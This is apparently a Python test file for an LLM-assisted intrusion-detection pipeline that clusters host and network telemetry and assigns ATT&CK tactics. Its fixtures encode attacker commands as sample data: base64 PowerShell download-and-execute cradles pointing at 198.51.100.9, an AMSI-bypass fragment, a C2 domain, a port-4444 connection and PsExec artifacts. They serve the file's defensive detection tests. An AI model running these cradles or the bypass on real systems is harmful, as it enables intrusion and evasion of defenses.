from __future__ import annotations

import base64
import unittest
from pathlib import Path
from unittest.mock import patch

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import (
    build_adjudicator_bundle,
    build_blindspot_audit_messages,
    build_investigator_initial_messages,
    build_ta_specialist_messages,
    render_evidence_bundle,
)
from submission_agent.context.skills import select_skills_for_scenario
from submission_agent.detectors.ta_semantics import build_semantic_ta_pool
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.env.cluster_ranking import build_cluster_card
from submission_agent.env.graph_builder import EntityCluster, ProcessNode, ScenarioEntityGraph
from submission_agent.env.witness_extractor import (
    cap_physical_ids,
    classify_process_events,
)
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult
from submission_agent.llm.structured import validate_role_output
from submission_agent.orchestration.cluster_selection import is_corroborated_deterministic_stage
from submission_agent.orchestration.nodes.adjudicate import (
    _collect_protected_lifecycle_ids,
    adjudicate_node,
)
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
)
from submission_agent.schema import CandidateHit, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox
from submission_agent.tools.protocol import ToolRegistry, ToolSpec


def _b64_utf16le(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class TestV13Features(unittest.TestCase):
    def test_v13_version_contract(self) -> None:
        self.assertEqual(PipelineConfig.load(environ={}).analyzer, DEFAULT_ANALYZER)

    def test_bundle_shares_one_cap_with_raw_leads_and_ta_views_share_a_timeline(self) -> None:
        graph = ScenarioEntityGraph("compact")
        for i in range(6):
            pid = f"row-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid, filepath="host.log", linenumber=i + 1, host="host",
                source_type="sysmon", event_type="Sysmon:1", timestamp=10.0 + i,
                command_line="long command " * 30,
            )
        first = EntityCluster("C001", ["host"], 10.0, 13.0, 1.0, event_ids=["row-0", "row-1", "row-2"])
        second = EntityCluster("C002", ["host"], 13.0, 14.0, 1.0, event_ids=["row-0", "row-3"])
        basket = EvidenceBasket(graph)
        hidden = basket.register_event("row-5")
        shown: set[str] = set()
        bundle = render_evidence_bundle(
            graph=graph, basket=basket, confirmed_clusters=[first, second],
            extra_pids=["row-2", "row-4", "row-4", "row-5", "unknown"],
            excluded_pids={"row-5"}, pid_to_clusters={}, max_events=3, max_line_len=90,
            shown_aliases=shown,
        )
        self.assertEqual({basket.alias_to_pid[a] for a in shown}, {"row-0", "row-3", "row-4"})
        rows = [line for line in bundle.splitlines() if line.startswith("E")]
        self.assertEqual(len(rows), 3)
        self.assertTrue(all(len(row) <= 90 for row in rows))
        self.assertNotRegex(bundle, r"\bP\d+\b")
        graph.events["row-2"].event_type = "WinSec:4624"
        render_evidence_bundle(
            graph=graph, basket=basket, confirmed_clusters=[first], extra_pids=[], excluded_pids=set(),
            pid_to_clusters={}, max_events=2, shown_aliases=shown,
        )
        self.assertEqual({basket.alias_to_pid[a] for a in shown}, {"row-0", "row-2"})

        anchor = basket.pid_to_alias["row-0"]
        draft = [{"ta": "TA0002", "evidence_aliases": [anchor, hidden]}]
        views = []
        for include in (False, True):
            messages = build_ta_specialist_messages(
                graph=graph, basket=basket, confirmed_ids=["row-4", "row-0", "row-0"],
                attack_summary="Observed activity", pid_to_clusters={}, draft_tactics=draft,
                include_draft=include, shown_aliases=shown,
            )
            views.append(messages[1]["content"])
            self.assertEqual({basket.alias_to_pid[a] for a in shown}, {"row-0", "row-4"})
        self.assertEqual(views[0], views[1].split("\nDraft tactics")[0])
        self.assertNotIn("Draft tactics", views[0])
        self.assertIn(f"TA0002 {anchor}", views[1])
        self.assertNotIn(f"{hidden} |", views[1])
        self.assertNotIn(hidden, views[1].split("\nDraft tactics")[1])

        for event in graph.events.values():
            event.event_type = "Sysmon:5"
            event.command_line = ""
        build_ta_specialist_messages(
            graph=graph, basket=basket, confirmed_ids=list(graph.events), attack_summary="Verified lifecycle",
            pid_to_clusters={}, max_events=2, shown_aliases=shown,
        )
        self.assertEqual(len(shown), 2)

    def test_truncated_tool_output_only_authorizes_structured_cluster_references(self) -> None:
        graph = ScenarioEntityGraph("tool-visibility")
        ids = [f"C{i:03d}" for i in range(1, 11)]
        graph.cluster_by_id = {cid: EntityCluster(cid, ["host"], 0, 1, 0) for cid in ids}
        basket = EvidenceBasket(graph)
        registry = ToolRegistry(basket)
        present = basket.register_event("present")
        hidden = basket.register_event("hidden")

        def handler(_args: dict[str, object]) -> tuple[str, int, int]:
            basket.register_visible_clusters(ids)
            return (
                "inspect_cluster(  c2, offset=0)\n  [c3 arbitrary card details] card\n"
                f"  {present} | process | cmd=echo C01 C10 {hidden} | cluster: c4\n"
                "group cid C5\n  [GRAPH_LINK] c6<->C7 (login)\n"
                "expand_event_context(E1) | clusters=C8,C9 | details\n" + "padding\n" * 120
                + f"{hidden} | hidden\n",
                len(ids), 0,
            )

        registry.register(ToolSpec("list_visible", "list_visible()", "test", handler))
        result = registry.execute_batch([{"tool": "list_visible"}], max_total_chars=350)
        self.assertIn("truncated", result.rendered_text)
        self.assertEqual(basket.visible_cluster_ids, set(ids[1:9]))
        self.assertEqual(result.shown_aliases, {present})

        graph.events["present"] = NormalizedEvent("present", "host.log", 1, "sysmon", image_path="example.exe")
        with patch.object(graph.store, "get_top_rare_entities", return_value={"rare_images": [{"pid": "present"}]}):
            initial = {hidden}
            build_blindspot_audit_messages(graph=graph, basket=basket, pid_to_clusters={}, shown_aliases=initial)
            self.assertEqual(initial, {present})
        toolbox = ForensicToolbox(graph, basket)
        detail_call = [{"tool": "read_event_detail", "args": {"alias": f"[{present.lower()}]"}}]
        with patch.object(graph.store, "read_raw_record", return_value=f"{hidden} | raw record text"):
            self.assertEqual(toolbox.execute_batch(detail_call).shown_aliases, {present})
            self.assertFalse(toolbox.execute_batch(detail_call).shown_aliases)

    def test_investigator_keeps_all_cards_and_bounds_optional_leads(self) -> None:
        graph = ScenarioEntityGraph("cards")
        for i in range(75):
            pid = f"row-{i}"
            cid = f"C{i + 1:03d}"
            graph.events[pid] = NormalizedEvent(pid, "host.log", i + 1, "sysmon", event_type="Sysmon:1")
            graph.clusters.append(EntityCluster(
                cid, ["host"], 1.0, 2.0, 1.0, event_ids=[pid],
                card_summary=f"[{cid}] " + "same detail " * 80,
            ))
        graph.cluster_by_id = {c.cluster_id: c for c in graph.clusters}
        graph.clusters[0].event_ids = list(graph.events)[:30]
        basket = EvidenceBasket(graph)

        def messages(cluster_count: int) -> str:
            return build_investigator_initial_messages(
                graph=graph, basket=basket, initial_clusters=graph.clusters[:cluster_count],
                is_compact=False, pid_to_clusters={}, preexpand_clusters=graph.clusters[:1],
                preexpand_pids=list(graph.events)[30:], max_preexpand_events=56,
            )[1]["content"]

        large = messages(75)
        cards = large.split("<TELEMETRY_DATA>\n")[1].split("\n</TELEMETRY_DATA>")[0].splitlines()
        self.assertEqual(len(cards), 75)
        self.assertTrue(cards[-1].startswith("[C075]"))
        self.assertLessEqual(sum(map(len, cards)), 22_500)
        self.assertNotIn("<INITIAL_LEAD_EVIDENCE>", large)
        self.assertFalse(basket.alias_to_pid)
        small = messages(2)
        self.assertIn("priority sample 8/30", small)
        self.assertIn("BLINDSPOT LEAD RAW EVENTS (4)", small)
        self.assertEqual(len(basket.alias_to_pid), 12)

    def test_v13_core_witness_recall_and_container_isolation(self) -> None:
        graph = ScenarioEntityGraph("v13-witness")
        node = ProcessNode(
            key="wks01:p1",
            host="wks01",
            image=r"C:\Windows\ADFS\Microsoft.IdentityServer.ServiceHost.exe",
            create_ts=100.0,
            is_create_seed=True,
        )
        ev_create = NormalizedEvent(
            physical_id="c1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=node.image,
        )
        ev_ntdll = NormalizedEvent(
            physical_id="m_ntdll",
            filepath="sysmon.xml",
            linenumber=3,
            source_type="sysmon",
            host="wks01",
            timestamp=100.2,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=r"C:\Windows\System32\ntdll.dll",
        )
        ev_mscoreei = NormalizedEvent(
            physical_id="m_mscoreei",
            filepath="sysmon.xml",
            linenumber=5,
            source_type="sysmon",
            host="wks01",
            timestamp=100.4,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=r"C:\Windows\System32\mscoreei.dll",
        )
        ev_ecar_kbase = NormalizedEvent(
            physical_id="m_ecar_kb",
            filepath="ecar.json",
            linenumber=6,
            source_type="ecar",
            host="wks01",
            timestamp=100.5,
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            image_path=node.image,
            target_path=r"C:\Windows\System32\kernelbase.dll",
        )
        ev_cache = NormalizedEvent(
            physical_id="f_cache",
            filepath="sysmon.xml",
            linenumber=7,
            source_type="sysmon",
            host="wks01",
            timestamp=101.0,
            event_type="Sysmon:11",
            action="11",
            image_path=node.image,
            target_path=r"C:\Users\alice\AppData\Local\Microsoft\Windows\PowerShell\StartupProfileData-NonInteractive",
        )
        ev_bat = NormalizedEvent(
            physical_id="f_bat",
            filepath="sysmon.xml",
            linenumber=8,
            source_type="sysmon",
            host="wks01",
            timestamp=101.1,
            event_type="Sysmon:11",
            action="11",
            image_path=node.image,
            target_path=r"C:\Users\Public\run.bat",
        )
        ev_rt = NormalizedEvent(
            physical_id="rt_svc",
            filepath="sysmon.xml",
            linenumber=9,
            source_type="sysmon",
            host="wks01",
            timestamp=101.2,
            event_type="Sysmon:8",
            action="8",
            image_path=r"C:\Windows\System32\svchost.exe",
        )
        ev_dns_rare = NormalizedEvent(
            physical_id="d_rare",
            filepath="sysmon.xml",
            linenumber=10,
            source_type="sysmon",
            host="wks01",
            timestamp=101.3,
            event_type="Sysmon:22",
            action="22",
            image_path=node.image,
            domain="c2.evil-example.net",
        )
        ev_flow_rpc = NormalizedEvent(
            physical_id="fl_135",
            filepath="sysmon.xml",
            linenumber=11,
            source_type="sysmon",
            host="wks01",
            timestamp=102.0,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="135",
        )
        ev_flow_eph = NormalizedEvent(
            physical_id="fl_eph",
            filepath="sysmon.xml",
            linenumber=12,
            source_type="sysmon",
            host="wks01",
            timestamp=102.1,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="52341",
        )
        ev_flow_smb = NormalizedEvent(
            physical_id="fl_445",
            filepath="sysmon.xml",
            linenumber=13,
            source_type="sysmon",
            host="wks01",
            timestamp=102.2,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="445",
        )

        all_evs = [
            ev_create,
            ev_ntdll,
            ev_mscoreei,
            ev_ecar_kbase,
            ev_cache,
            ev_bat,
            ev_rt,
            ev_dns_rare,
            ev_flow_rpc,
            ev_flow_eph,
            ev_flow_smb,
        ]
        for ev in all_evs:
            graph.events[ev.physical_id] = ev
        node.create_ids = ["c1"]
        node.module_events = [ev_ntdll, ev_mscoreei, ev_ecar_kbase]
        node.sysmon7_targets = {ev_mscoreei.target_path.replace("\\", "/").lower()}
        node.action_ids = ["f_cache", "f_bat", "rt_svc", "d_rare"]
        node.flow_events = [ev_flow_rpc, ev_flow_eph, ev_flow_smb]
        graph.ext_dom_total_hits["c2.evil-example.net"] = 1

        core, ambient = classify_process_events(graph, node, is_container=False)
        for pid in ("c1", "f_bat", "rt_svc", "d_rare", "fl_445", "fl_135", "fl_eph", "m_ntdll", "m_mscoreei", "m_ecar_kb"):
            self.assertIn(pid, core)
        self.assertIn("f_cache", ambient)
        self.assertNotIn("f_cache", core)

        core_cont, amb_cont = classify_process_events(graph, node, is_container=True)
        self.assertIn("fl_135", core_cont)
        self.assertIn("fl_445", core_cont)
        self.assertIn("rt_svc", core_cont)
        self.assertIn("fl_eph", amb_cont)
        self.assertNotIn("fl_eph", core_cont)

    def test_v13_cap_physical_ids_prioritizes_sensitive_5145(self) -> None:
        graph = ScenarioEntityGraph("v13-cap")
        pids: list[str] = []
        for i in range(6):
            pid = f"term-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="sec.xml",
                linenumber=i + 1,
                source_type="win_security",
                host="dc01",
                timestamp=100.0 + i,
                event_type="WinSec:4689",
                action="4689",
            )
            pids.append(pid)
        graph.events["smb-5145"] = NormalizedEvent(
            physical_id="smb-5145",
            filepath="sec.xml",
            linenumber=99,
            source_type="win_security",
            host="dc01",
            timestamp=200.0,
            event_type="WinSec:5145",
            action="5145",
            target_path=r"\\*\ADMIN$\PSEXESVC.exe",
        )
        pids.append("smb-5145")
        c = EntityCluster(
            cluster_id="C001",
            hosts=["dc01"],
            start_ts=100.0,
            end_ts=200.0,
            score=5.0,
            event_ids=pids,
            core_witness_ids=pids,
        )
        capped = cap_physical_ids(
            graph=graph,
            clusters=[c],
            excluded_pids=set(),
            extra_ids=[],
            must_keep_ids=[],
            max_physical_ids=3,
            apply_cohesion=False,
        )
        self.assertEqual(len(capped), 3)
        self.assertIn("smb-5145", capped)

    def test_v13_ta0005_calibration_narrowing(self) -> None:
        enc_exec = _b64_utf16le("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')")
        ev_exec = NormalizedEvent(
            physical_id="ps1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=f"powershell.exe -w hidden -ExecutionPolicy Bypass -enc {enc_exec}",
        )
        hits_exec = evaluate_universal_rules(ev_exec)
        self.assertTrue(
            any(h.rule_id == "EXEC_PS_ENCODED" and h.tactics == ("TA0002",) for h in hits_exec)
        )

        enc_amsi = _b64_utf16le("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/b.ps1')")
        ev_amsi = NormalizedEvent(
            physical_id="ps2",
            filepath="sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            host="wks01",
            timestamp=105.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=f"powershell.exe -enc {enc_amsi}",
        )
        hits_amsi = evaluate_universal_rules(ev_amsi)
        self.assertTrue(any("TA0005" in h.tactics for h in hits_amsi))

        sem_obf = build_semantic_ta_pool(["ps1"], events_by_id={"ps1": ev_exec}, rule_hits_by_id={"ps1": hits_exec})
        self.assertIn("TA0002", sem_obf)
        self.assertIn("TA0005", sem_obf)
        sem_amsi = build_semantic_ta_pool(["ps2"], events_by_id={"ps2": ev_amsi}, rule_hits_by_id={"ps2": hits_amsi})
        self.assertIn("TA0005", sem_amsi)

        enc_ops = _b64_utf16le("&chcp.com 65001 > $null\n$exec_wrapper_str = [System.Console]::In.ReadToEnd()")
        ev_ops = NormalizedEvent(
            physical_id="ps_ops",
            filepath="sysmon.xml",
            linenumber=3,
            source_type="sysmon",
            host="wks01",
            timestamp=110.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Windows\System32\wsmprovhost.exe",
            command_line=f"powershell.exe -EncodedCommand {enc_ops}",
        )
        sem_ops = build_semantic_ta_pool(["ps_ops"], events_by_id={"ps_ops": ev_ops}, rule_hits_by_id={})
        self.assertNotIn("TA0005", sem_ops)

    def test_v13_grouped_adjudication_and_session_and_sensor_protections(self) -> None:
        graph = ScenarioEntityGraph("v13-adj")
        graph.sensor_hosts.add("sensor-net")
        c1_pids: list[str] = []
        ev_c1_proc = NormalizedEvent(
            physical_id="p_main",
            filepath="ecar.json",
            linenumber=1,
            source_type="ecar",
            host="lnx-01",
            timestamp=100.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/tmp/implant",
            command_line="/tmp/implant",
        )
        graph.events["p_main"] = ev_c1_proc
        graph.rule_hits_by_id["p_main"] = [
            CandidateHit("p_main", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002", "TA0005"), "temp bin")
        ]
        graph.procs["lnx-01:p1"] = ProcessNode(
            key="lnx-01:p1",
            host="lnx-01",
            image="/tmp/implant",
            create_ts=100.0,
            create_ids=["p_main"],
            has_novel_image=True,
            rule_hits=list(graph.rule_hits_by_id["p_main"]),
        )
        c1_pids.append("p_main")

        ev_login = NormalizedEvent(
            physical_id="p_login",
            filepath="ecar.json",
            linenumber=2,
            source_type="ecar",
            host="lnx-01",
            timestamp=95.0,
            event_type="eCAR:USER_SESSION:LOGIN",
            action="LOGIN",
            user="root",
        )
        ev_anc = NormalizedEvent(
            physical_id="p_anc",
            filepath="ecar.json",
            linenumber=3,
            source_type="ecar",
            host="lnx-01",
            timestamp=96.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/bin/login",
        )
        graph.events["p_login"] = ev_login
        graph.events["p_anc"] = ev_anc
        c1_pids.extend(["p_login", "p_anc"])

        noise_pids: list[str] = []
        for i in range(5):
            pid = f"noise-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="sysmon.xml",
                linenumber=10 + i,
                source_type="sysmon",
                host="lnx-01",
                timestamp=110.0 + i,
                event_type="Sysmon:7",
                action="7",
                image_path="/usr/bin/helper",
                target_path=f"/usr/lib/libfoo{i}.so",
            )
            noise_pids.append(pid)
            c1_pids.append(pid)

        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["lnx-01"],
            start_ts=95.0,
            end_ts=120.0,
            score=6.0,
            process_keys=["lnx-01:p1"],
            login_ids=["p_login"],
            ancestor_ids=["p_anc"],
            event_ids=c1_pids,
            core_witness_ids=c1_pids,
            rule_hits=list(graph.rule_hits_by_id["p_main"]),
            max_rule_score=0.90,
            has_novel_image=True,
        )

        ev_z1 = NormalizedEvent(
            physical_id="z1",
            filepath="conn.json",
            linenumber=1,
            source_type="zeek_conn",
            host="sensor-net",
            timestamp=105.0,
            event_type="zeek:conn",
            dst_ip="198.51.100.50",
            dst_port="4444",
        )
        graph.events["z1"] = ev_z1
        z_hits = [
            CandidateHit("z1", "universal_rules", "C2_SUSPICIOUS_PORT", 0.86, ("TA0011",), "c2"),
            CandidateHit("z1", "sequence_detectors", "RECON_NET_SCAN_BURST", 0.85, ("TA0043",), "scan"),
        ]
        graph.rule_hits_by_id["z1"] = z_hits
        c2 = EntityCluster(
            cluster_id="C002",
            hosts=["sensor-net"],
            start_ts=105.0,
            end_ts=110.0,
            score=5.2,
            event_ids=["z1"],
            core_witness_ids=["z1"],
            rule_hits=z_hits,
            max_rule_score=0.86,
            modalities=["zeek_conn"],
        )
        graph.clusters = [c1, c2]
        graph.cluster_by_id = {"C001": c1, "C002": c2}

        protected = _collect_protected_lifecycle_ids(graph, [c1])
        self.assertIn("p_login", protected)
        self.assertIn("p_anc", protected)
        self.assertTrue(is_corroborated_deterministic_stage(graph, c2, [c1]))

        basket = EvidenceBasket(graph)
        basket.register_visible_clusters(["C001", "C002"], is_initial=True)
        msgs_pt, _ = build_adjudicator_bundle(
            graph=graph,
            basket=basket,
            confirmed_clusters=[c1, c2],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="implant chain",
            pid_to_clusters={},
        )
        bundle_txt = msgs_pt[1]["content"]
        self.assertIn("CLUSTER C001 [PROPOSED]", bundle_txt)
        self.assertIn("RULE:EXEC_TEMP_SHM_BINARY", bundle_txt)
        self.assertIn("sensor-net", bundle_txt)

        val = validate_role_output(
            "adjudicator",
            {
                "action": "verdict",
                "verdict": "attack",
                "confirmed_clusters": ["C001"],
                "exclude_event_aliases": ["e1", "E2"],
            },
            valid_clusters={"C001", "C002"},
        )
        self.assertTrue(val.ok)
        self.assertEqual(val.normalized["exclude_event_aliases"], ["E1", "E2"])

        class _StubRouter(ModelRouter):
            def __init__(self, cfg: PipelineConfig) -> None:
                budget = BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0)
                client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
                super().__init__(client=client, config=cfg, available_models=["deepseek-v4.1-flash", "glm-5.3"])
                self._vote_calls = 0

            def call_structured(self, **kwargs):
                with self._lock:
                    self._vote_calls += 1
                    vote_idx = self._vote_calls
                clusters = ["C001", "C002"] if vote_idx == 1 else ["C001"]
                used_mdl = str(kwargs.get("model") or ("deepseek-v4.1-flash" if vote_idx == 1 else "glm-5.3"))
                return StructuredCallResult(
                    ok=True,
                    data={
                        "action": "finalize",
                        "verdict": "attack",
                        "confirmed_clusters": clusters,
                        "exclude_event_aliases": [basket.register_event("p_login")],
                    },
                    response=None,
                    model=used_mdl,
                    effort="low",
                    cost_cny=0.01,
                )

        cfg = PipelineConfig.load()
        ctx = ScenarioRunContext(
            scenario_name="v13-adj",
            index_path=Path("Label_Index.json"),
            data_dir=Path("data"),
            config=cfg,
            runtime_env=RuntimeEnv(
                data_path=Path("data"),
                answer_path=Path("answer"),
                openai_base_url="http://localhost:9999/v1",
                openai_api_key="k",
                openai_models=("deepseek-v4.1-flash", "glm-5.3"),
            ),
            budget=BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0),
            llm_client=None,
            scenario_budget_cny=2.0,
        )
        state = InvestigationState(
            ctx=ctx,
            can_use_llm=True,
            graph=graph,
            basket=basket,
            toolbox=ForensicToolbox(graph, basket),
            router=_StubRouter(cfg),
            deterministic_clusters=[c1, c2],
            proposal=InvestigationProposal(verdict="attack", confirmed_clusters=[c1], confidence=0.9),
            rem_budget=2.0,
        )
        adjudicate_node(state)
        self.assertIn("p_main", state.final_confirmed_ids)
        self.assertIn("p_login", state.final_confirmed_ids)
        self.assertIn("p_anc", state.final_confirmed_ids)
        self.assertIn("z1", state.final_confirmed_ids)
        for npid in noise_pids:
            self.assertIn(npid, state.final_confirmed_ids)

    def test_v13_skills_and_winrm_decoded_visibility(self) -> None:
        skills = select_skills_for_scenario({"syslog": 50, "zeek_conn": 120}, max_skills=3)
        self.assertTrue(any(sk.skill_id == "linux_zeek_cross_source" for sk in skills))

        wrapper = "&chcp.com 65001 > $null\n$exec_wrapper_str = [System.Console]::In.ReadToEnd()\nInvoke-Expression $exec_wrapper_str"
        enc_wrapper = _b64_utf16le(wrapper)
        ev = NormalizedEvent(
            physical_id="w1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="win01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Windows\System32\wsmprovhost.exe",
            command_line=f"powershell.exe -EncodedCommand {enc_wrapper}",
        )
        line = ev.to_prompt_line(max_len=400, alias="E1")
        self.assertIn("$exec_wrapper_str", line)

        graph = ScenarioEntityGraph("v13-card")
        graph.events["w1"] = ev
        graph.procs["win01:p1"] = ProcessNode(
            key="win01:p1",
            host="win01",
            image=ev.image_path,
            parent_image=ev.parent_image,
            command_line=ev.command_line,
            create_ts=100.0,
            create_ids=["w1"],
        )
        _, card = build_cluster_card(
            graph,
            cluster_id="C001",
            hosts=["win01"],
            evs=[ev],
            pkeys=["win01:p1"],
            uniq_hits=[],
            modalities=["sysmon"],
            login_ids=[],
            has_novel_img=False,
        )
        self.assertIn("$exec_wrapper_str", card)


if __name__ == "__main__":
    unittest.main()
